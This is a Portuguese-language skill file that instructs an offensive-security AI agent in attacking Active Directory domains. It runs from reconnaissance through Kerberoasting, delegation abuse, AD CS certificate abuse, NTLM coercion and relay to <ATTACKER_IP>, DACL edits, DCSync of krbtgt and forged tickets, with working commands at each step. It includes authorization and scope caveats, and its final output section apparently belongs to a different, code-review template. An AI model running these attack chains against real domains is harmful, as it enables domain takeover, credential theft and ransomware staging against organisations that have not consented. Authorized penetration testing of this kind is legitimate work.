---
name: active-directory
description: Ataque da camada de identidade em domínio AD/Kerberos - roasting, abuso de delegação, AD CS (ESC1-ESC17), coerção e relay NTLM, abuso de DACL e extração de credenciais até comprometer o domínio
license: Apache-2.0
metadata:
  author: anubis
  category: appsec
---

# Active Directory

> Só com autorização. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Se o alvo não está in-scope, pare.

## Quando usar
Use quando o alvo for um domínio Active Directory / Kerberos e o trabalho for a própria camada de identidade: roasting de contas, flags de delegação, templates de certificado do AD CS, coerção e relay de NTLM, DACLs permissivas e extração de credenciais. Não confunda com a aplicação web publicada na frente do domínio - essa é outra superfície, com outra skill; aqui o foco é o plano de autenticação do AD em si. Se o host Linux ou Windows que você já tem está integrado ao domínio, encadeie com `linux-privesc`/`windows-privesc` para o privilégio local e volte para cá quando tiver uma credencial de domínio na mão.

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); confirme o alvo in-scope antes de qualquer comando.
- Sandbox ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).
- Alcance de rede real até o DC/subnet: boa parte do que vem a seguir fala Kerberos/LDAP/SMB/RPC direto com o controlador. Teste a conectividade antes de decidir qualquer coisa.

## Procedimento
Comprometer AD quase nunca passa por corrupção de memória; é quase sempre má configuração. Uma conta de serviço roastable, uma flag de delegação, um template de certificado vulnerável ou uma ACL frouxa demais já é suficiente para levar um usuário comum de domínio até Domain Admin. Quase todo passo exige uma credencial de domínio válida (ou um foothold de onde coagir uma), e quase todo caminho termina em DCSync ou ticket forjado. O jogo é em cima de Kerberos, LDAP, NTLM, SMB e AD CS - trate o domínio como um grafo de identidades e persiga a aresta mais curta, não a mais barulhenta.

### Superfície de ataque

**Serviços por domain controller**
- Kerberos (88/tcp+udp), LDAP/LDAPS (389/636), Global Catalog (3268/3269)
- SMB (445), RPC/DCE endpoint mapper (135) + portas dinâmicas altas, NetBIOS (137-139)
- DNS (53), integrado ao AD e muitas vezes com atualização dinâmica aberta (ADIDNS)
- WinRM (5985/5986), RDP (3389), MSSQL (1433) nos member servers
- AD CS: Certificate Authority + web enrollment (`/certsrv`, `/ADPolicyProvider_CEP_*`, ES/CES)

**Principals e objetos**
- Usuários, computadores (contas `$`), gMSA/sMSA, grupos, GPOs, OUs, trusts
- `servicePrincipalName`, flags de `userAccountControl`, `msDS-AllowedToDelegateTo`, `msDS-AllowedToActOnBehalfOfOtherIdentity`, `msDS-KeyCredentialLink`
- DACLs dos objetos (GenericAll/GenericWrite/WriteDacl/WriteOwner/AddSelf)

**Fronteiras de confiança**
- Intra-floresta (pai/filho), inter-floresta, externa, SID history
- `MachineAccountQuota` (padrão 10, ou seja: qualquer usuário consegue ingressar contas de computador)

Cada item acima vira um vetor ou uma edge de grafo mais à frente; levante tudo isso cedo para não voltar a enumerar depois que o ruído já subiu.

### Reconhecimento

**Sem credencial (anônimo / pré-auth)**
```
# Domain + naming context from LDAP rootDSE
nmap -Pn -p 389 --script ldap-rootdse <DC>
# SMB null session / signing / OS
nmap -Pn -p445 --script "smb-os-discovery,smb2-security-mode" <DC>
enum4linux-ng -A <DC>
# Username-less user enum via Kerberos pre-auth
kerbrute userenum -d <DOMAIN> --dc <DC> users.txt
```
O `rootDSE` do LDAP entrega naming context e nome de domínio sem autenticar; o `smb2-security-mode` já diz se o signing é obrigatório (decide depois se relay vale ou não); o `kerbrute userenum` separa usuário válido de inválido pela resposta de pré-auth, sem gastar tentativa de senha e sem lockout.

**Com qualquer usuário válido**
```
nxc ldap <DC> -u <USER> -p <PASS>                       # confirm creds + domain info
nxc smb <SUBNET> -u <USER> -p <PASS> --shares           # readable/writable shares
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --pass-pol
ldapdomaindump ldap://<DC> -u '<DOMAIN>\<USER>' -p <PASS>
```
A primeira linha valida que a credencial funciona e devolve dado de domínio; a varredura de shares em toda a subnet costuma vazar senha em script, backup e config; a política de senha (`--pass-pol`) diz quantas tentativas você tem antes de lockout, o que governa qualquer brute posterior.

**Grafo do BloodHound (o passo que mais rende)**
```
bloodhound-ce-python -d <DOMAIN> -u <USER> -p <PASS> -c All -ns <DC_IP> --zip
# or, remote SharpHound-equivalent collector:
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound --collection-method All --dns-server <DC_IP>
```
Importe no BloodHound (CE) e rode as queries prontas "Shortest paths to Domain Admins" e "Owned principals" antes de qualquer outra coisa. O grafo transforma horas de chute em um caminho nomeado; marcar os nós já owned é o que faz as queries de caminho renderem de verdade.

### Vulnerabilidades-chave

#### Kerberos Roasting

**Kerberoasting** - qualquer usuário autenticado solicita um service ticket (RC4, `$krb5tgs$23$`) de uma conta com SPN e quebra offline. Valem as contas de serviço com senha definida por humano; contas de máquina normalmente não quebram.
```
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt
# or impacket
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER>:<PASS> -outputfile kerb.txt
hashcat -m 13100 kerb.txt wordlist.txt
```
Barulho baixo e sem necessidade de privilégio: é um dos primeiros tiros a dar. O blob `$krb5tgs$23$` é RC4 justamente porque é mais fácil de quebrar; se vier só AES, a conta não é alvo prático de offline.

**AS-REP Roasting** - contas com `DONT_REQ_PREAUTH` entregam um blob `$krb5asrep$23$` quebrável sem credencial nenhuma, bastando conhecer o username.
```
GetNPUsers.py <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP>
hashcat -m 18200 asrep.txt wordlist.txt
```
É o roast que dispensa até a credencial inicial: junte com o `kerbrute userenum` para ter a lista de usernames válidos e dispare.

**Kerberoasting direcionado** - com GenericAll/GenericWrite sobre um usuário, adicione um SPN, faça o roast e remova o SPN em seguida. A remoção do SPN depois do request é o que mantém a ação reversível e discreta.

#### Abuso de delegação

- **Unconstrained** (`TRUSTED_FOR_DELEGATION`) - comprometa o host, coaja um DC/DA a autenticar nele (PrinterBug/PetitPotam), capture o TGT dele no LSA e reutilize. Leva direto a DCSync.
- **Constrained** (`msDS-AllowedToDelegateTo`) - S4U2Self + S4U2Proxy para se passar por qualquer usuário no SPN listado; trocar a classe de serviço do SPN (`cifs`/`host`/`ldap`) amplia o acesso.
- **RBCD** (`msDS-AllowedToActOnBehalfOfOtherIdentity`) - com escrita sobre um objeto de computador e `MachineAccountQuota>0`, crie um computador falso, configure RBCD e use S4U para obter um ticket de admin naquele host.
```
# RBCD chain
addcomputer.py -computer-name FAKE$ -computer-pass P@ss <DOMAIN>/<USER>:<PASS>
rbcd.py -delegate-from FAKE$ -delegate-to TARGET$ -action write <DOMAIN>/<USER>:<PASS>
getST.py -spn cifs/target.<DOMAIN> -impersonate Administrator <DOMAIN>/FAKE$:P@ss
```
A cadeia RBCD é o caminho mais comum na prática porque só precisa de escrita sobre o objeto de computador alvo e da quota padrão de contas de máquina. A troca de classe de SPN no constrained é detalhe que muita gente perde: um ticket `host/` pode não dar o que `cifs/` dá no mesmo alvo.

#### AD Certificate Services (ESC1-ESC17)

Hoje o AD CS costuma ser o caminho de maior retorno: um template mal configurado promove um usuário comum a DA e sobrevive a reset de senha. Enumere primeiro:
```
certipy find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC_IP> -vulnerable -stdout
```
- **ESC1** - template que aceita SAN do solicitante + EKU de client-auth, então peça um certificado como `administrator`:
  ```
  certipy req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <T> -upn administrator@<DOMAIN>
  certipy auth -pfx administrator.pfx -dc-ip <DC_IP>          # → NT hash / TGT
  ```
- **ESC8** - relay NTLM para o web-enrollment da CA (coaja um DC, faça relay para `/certsrv`), obtenha o certificado do DC e faça DCSync.
- **Demais ESC** - ESC2/3 (any-purpose/enrollment-agent), ESC4 (DACL do template gravável, vira ESC1), ESC6 (`EDITF_ATTRIBUTESUBJECTALTNAME2` na CA), ESC7 (direitos de CA officer), ESC9/10 (mapeamento de certificado fraco), ESC11 (relay RPC), ESC13 (issuance-policy para grupo), ESC15 (app-policy em templates v1). `certipy find -vulnerable` aponta cada um.

O apelo do AD CS é que o certificado emitido continua valendo mesmo depois que a senha do alvo é trocada: é persistência de credencial embrulhada em má configuração. Por isso ele muitas vezes é o caminho mais curto até DA e independe do grafo do BloodHound.

#### Coerção e relay NTLM

Force uma máquina privilegiada a autenticar em você e faça relay dessa autenticação para um serviço que não exige signing/EPA (LDAP, AD CS, SMB).
```
# 1. Start the relay (LDAP → RBCD, or AD CS → cert)
ntlmrelayx.py -t ldap://<DC> --delegate-access --no-dump
ntlmrelayx.py -t http://<CA>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2. Coerce a target to authenticate
coercer coerce -u <USER> -p <PASS> -t <TARGET> -l <ATTACKER_IP>
PetitPotam.py -u <USER> -p <PASS> <ATTACKER_IP> <DC>          # MS-EFSR
printerbug.py <DOMAIN>/<USER>:<PASS>@<TARGET> <ATTACKER_IP>   # MS-RPRN
```
Ordem importa: suba o relay primeiro, depois dispare a coerção, porque a autenticação coagida chega em segundos e você não quer perdê-la. Escolha o alvo do relay antes (LDAP para RBCD, AD CS para certificado); se o serviço alvo exige signing ou channel binding, o relay simplesmente falha e não é explorável. Envenenamento de LLMNR/NBT-NS/mDNS com Responder captura hashes NetNTLMv2 no segmento de broadcast, para quebra offline ou relay.

#### Abuso de DACL / objetos

Partindo das edges do BloodHound:
- **GenericAll/GenericWrite** num usuário - Kerberoast direcionado ou Shadow Credentials (`msDS-KeyCredentialLink` via Certipy/pywhisker, depois PKINIT para NT hash).
- **WriteDacl/WriteOwner** - conceda GenericAll a si mesmo e depois direitos de DCSync no objeto do domínio.
- **ForceChangePassword** - resete a senha do alvo.
- **AddMember** num grupo privilegiado - adicione a si mesmo.
- **Direitos de edição de GPO** - empurre scheduled task imediata ou admin local nas OUs vinculadas.
```
# Shadow Credentials (no password reset needed, stealthier)
certipy shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC_IP>
# bloodyAD for generic DACL edits
bloodyAD -u <USER> -p <PASS> -d <DOMAIN> --host <DC> add genericAll <TARGET_DN> <USER>
```
Cada bullet aqui é uma edge que o grafo já nomeou: caminhe de owned para alto valor sempre pela aresta mais silenciosa. Shadow Credentials é preferível a ForceChangePassword porque não derruba a senha legítima do alvo (reversível, não bloqueia a conta, não precisa de plaintext).

#### Credenciais e domínio inteiro

- **DCSync** (com direitos de replicação, `DS-Replication-Get-Changes*`) despeja qualquer hash, inclusive `krbtgt`:
  ```
  secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC> -just-dc-user krbtgt
  nxc smb <DC> -u <USER> -p <PASS> --ntds        # full NTDS.dit
  ```
- **Golden ticket** (hash de `krbtgt`), **Silver ticket** (hash da conta de serviço) e **Diamond ticket** - forje TGTs/STs para persistência.
- **Pass-the-Hash / OverPass-the-Hash / Pass-the-Ticket** - reutilize hashes NT ou tickets Kerberos sem o plaintext.
- **LAPS / gMSA** - `ms-Mcs-AdmPwd` ou `msDS-ManagedPassword` legíveis entregam admin local ou credencial de serviço.

DCSync em `krbtgt` é a prova final de comprometimento do domínio, mas não é o lugar de persistir num engajamento de cliente: puxe o hash para comprovar e pare. Golden ticket e cia. são persistência, e persistência só com o escopo dizendo expressamente que pode.

#### CVEs sem auth conhecidos (dependem de patch)

- **ZeroLogon** (CVE-2020-1472) - zera a conta de máquina do DC; DA instantâneo em DC sem patch.
- **noPac** (CVE-2021-42278/42287) - spoofing de sAMAccountName para se passar pelo DC.
- **PrintNightmare** (CVE-2021-1675/34527), **PetitPotam** (MS-EFSR sem auth antes do KB5005413).
Confirme a versão/patch antes de disparar - são destrutivos. ZeroLogon em particular corrompe a senha da conta de máquina do DC se o restore não for feito direito: só dispare com approval e sabendo como reverter.

### Técnicas avançadas

- **UnPAC-the-hash** - recupera o hash NT a partir de autenticação PKINIT/certificado (o `auth` do Certipy imprime).
- **Cadeia de spoofing de sAMAccountName** (noPac) com `MachineAccountQuota>0` e DCs sem patch.
- **Injeção de SID history** entre trusts, para escalar entre domínios/florestas.
- **Envenenamento de ADIDNS** - registros wildcard via LDAP autenticado para interceptar resolução de nomes.
- **Timeroast** - roast de senhas de conta de computador via NTP quando o DC expõe MS-SNTP.

### Metodologia de teste

1. **Foothold** - confirme que a credencial funciona (`nxc ldap/smb`), anote privilégios, `MachineAccountQuota` e a política de senha.
2. **BloodHound primeiro** - colete e gere o grafo antes de qualquer trabalho manual; marque o principal como owned e leia os caminhos até DA.
3. **Coleta de baixo ruído** - AS-REP roast (sem auth), Kerberoast, LAPS/gMSA legíveis, senhas de GPP no SYSVOL.
4. **AD CS** - `certipy find -vulnerable`; muitas vezes é o caminho mais curto e independe do grafo.
5. **DACL** - percorra as edges de owned para alto valor; prefira Shadow Credentials a reset de senha (reversível e mais silencioso).
6. **Delegação** - enumere unconstrained/constrained/RBCD; encadeie com coerção quando precisar de autenticação privilegiada.
7. **Coerção + relay** - só onde signing/EPA está desligado; escolha antes o alvo do relay (LDAP/AD CS).
8. **Comprove o domínio** - DCSync em `krbtgt` ou num usuário alvo, e pare. Não persista (golden ticket) em engajamento de cliente, salvo se estiver no escopo.

### Validação

1. Exiba a má configuração exata (SPN, flag de `userAccountControl`, flags de template, ACE, patch ausente) com a saída crua da ferramenta.
2. Demonstre o privilégio obtido: senha de conta de serviço quebrada, certificado emitido autenticando como usuário privilegiado ou hash NT vindo do DCSync.
3. Entregue a cadeia inteira - principal owned → edge/má configuração → passo de escalada → acesso resultante - com comandos e evidência em cada salto.
4. Amarre o impacto a uma identidade concreta (ex.: "usuário `svc-sql` → Domain Admins"), não a um genérico "o AD está mal configurado".
5. Para coerção/relay, capture a autenticação coagida e também a ação relayada concluída.

### Falsos positivos

- SPN Kerberoastable em conta de máquina: a senha é aleatória de 120 caracteres, inquebrável na prática - não é finding por si só.
- `certipy find` marca um template como vulnerável a ESC, mas os direitos de enrollment excluem seu principal (confira `Enrollment Rights` / `Requires Manager Approval`).
- Flags de delegação presentes, mas a conta está desabilitada ou o SPN alvo é inalcançável.
- O alvo do relay exige signing SMB/LDAP ou channel binding (EPA): o relay falha, não é explorável.
- DCs totalmente atualizados: ZeroLogon/noPac/PetitPotam reportam "not vulnerable".
- Share "gravável" que só expõe um caminho redirecionado/em quarentena, sem conteúdo útil.

### Impacto

- Comprometimento do domínio inteiro (e muitas vezes da floresta): leitura e modificação de todos os objetos, credenciais e dados.
- Acesso persistente que sobrevive a patch via golden ticket, certificado forjado ou SID history.
- Movimento lateral para todo host ingressado no domínio (file servers, bancos, hypervisors).
- Raio de explosão de ransomware: DA é o pivô padrão para deploy em todo o domínio.

### Dicas de campo

1. BloodHound antes de força bruta: o grafo troca horas de chute por um caminho nomeado - marque sempre os nós owned.
2. AS-REP roasting e `certipy find` cedo: ambos silenciosos, e um nem precisa de credencial.
3. Shadow Credentials é melhor que reset de senha quando você tem escrita: reversível, não bloqueia a conta, dispensa plaintext.
4. Corrija clock skew antes de mexer com Kerberos (`sudo ntpdate <DC>` ou `faketime`); `KRB_AP_ERR_SKEW` mata operações de ticket.
5. Use FQDNs e aponte `/etc/resolv.conf` para o DC (ou `--dns-server`): Kerberos e referrals LDAP quebram com IP puro.
6. `nxc` (NetExec) sucedeu o CrackMapExec (sem manutenção); use `nxc` com `--gen-relay-list`, `--bloodhound` e os módulos `-M`.
7. Combine com as skills `nmap` (descoberta de serviço/porta) e `authentication_jwt` quando o domínio expõe SSO web (ADFS/SAML).

### Ferramentas

**Nenhuma ferramenta de AD vem no sandbox por padrão** - a imagem traz só ferramental de foco web por padrão. Instale o que a tarefa pedir; o sandbox tem `pipx`, `pip`, `go`, `git` e os repositórios apt do Ubuntu. Teste de AD também exige **alcance de rede até o DC/subnet alvo**, que o sandbox padrão de alvo web normalmente não tem - confirme a conectividade antes.

```
# Python identity toolkit (impacket = GetUserSPNs/GetNPUsers/secretsdump/ntlmrelayx/getST/addcomputer/rbcd)
pipx install impacket
pipx install netexec            # nxc - CME successor: ldap/smb/winrm enum, roasting, bloodhound, ntds
pipx install certipy-ad         # AD CS enum + ESC1-ESC17 abuse, shadow credentials
pipx install bloodhound-ce      # bloodhound-ce-python collector (BloodHound CE ingestor)
pipx install coercer            # multi-protocol coercion (MS-EFSR/RPRN/DFSNM/FSRVP)
pipx install bloodyAD           # DACL / LDAP object edits over LDAP
pipx install ldapdomaindump     # LDAP dumper (bloodhound.py author)
go install github.com/ropnop/kerbrute@latest   # kerbrute (Go) - user enum / pre-auth brute

# apt packages (Ubuntu)
sudo apt-get install -y smbclient ldap-utils krb5-user enum4linux-ng responder hashcat john
```

- **NetExec (`nxc`)** - canivete de enum/exec em smb/ldap/winrm/mssql; valida credencial, caça shares, `--kerberoasting`, `--bloodhound`, `--ntds`.
- **impacket** - as primitivas canônicas e scriptáveis (roasting, S4U, relay, secretsdump, forja de ticket).
- **Certipy** - AD CS: `find -vulnerable`, `req`, `auth`, `shadow`, relay; cobre todo o conjunto ESC1-ESC17.
- **BloodHound CE + coletor** - grafo de caminhos de ataque; a primeira coisa a rodar com qualquer credencial válida.
- **Responder / ntlmrelayx / Coercer / PetitPotam** - a cadeia envenenamento → coerção → relay (precisa de acesso L2 ou alvo coercível).
- **hashcat / john** - quebra offline dos blobs `$krb5tgs$`/`$krb5asrep$` (modos `13100` / `18200`).

Humanos costumam usar BloodHound com GUI e tooling C# no lado Windows (SharpHound, Rubeus, Certify, PowerView); dentro do sandbox, prefira os equivalentes Python/Linux acima (`bloodhound-ce-python`, impacket, Certipy, `nxc`).

### Resumo

Comprometer AD é um problema de grafo: parta de uma credencial válida, mapeie caminhos com BloodHound e encadeie as más configurações - contas roastable, flags de delegação, templates de certificado vulneráveis, coerção+relay e DACLs frouxas - até chegar a DCSync ou ticket forjado. Os domínios caem no plano de identidade (Kerberos/LDAP/NTLM/SMB/AD CS), não no perímetro.

## Evidência a capturar
- Trecho de código/configuração vulnerável com caminho e linha,
- Fluxo do input controlável até o sink,
- Requisição de validação dinâmica quando o alvo estiver acessível.

## Saída esperada
Findings de código com severidade, CVSS, CWE/OWASP, patch sugerido e evidência vinculada.
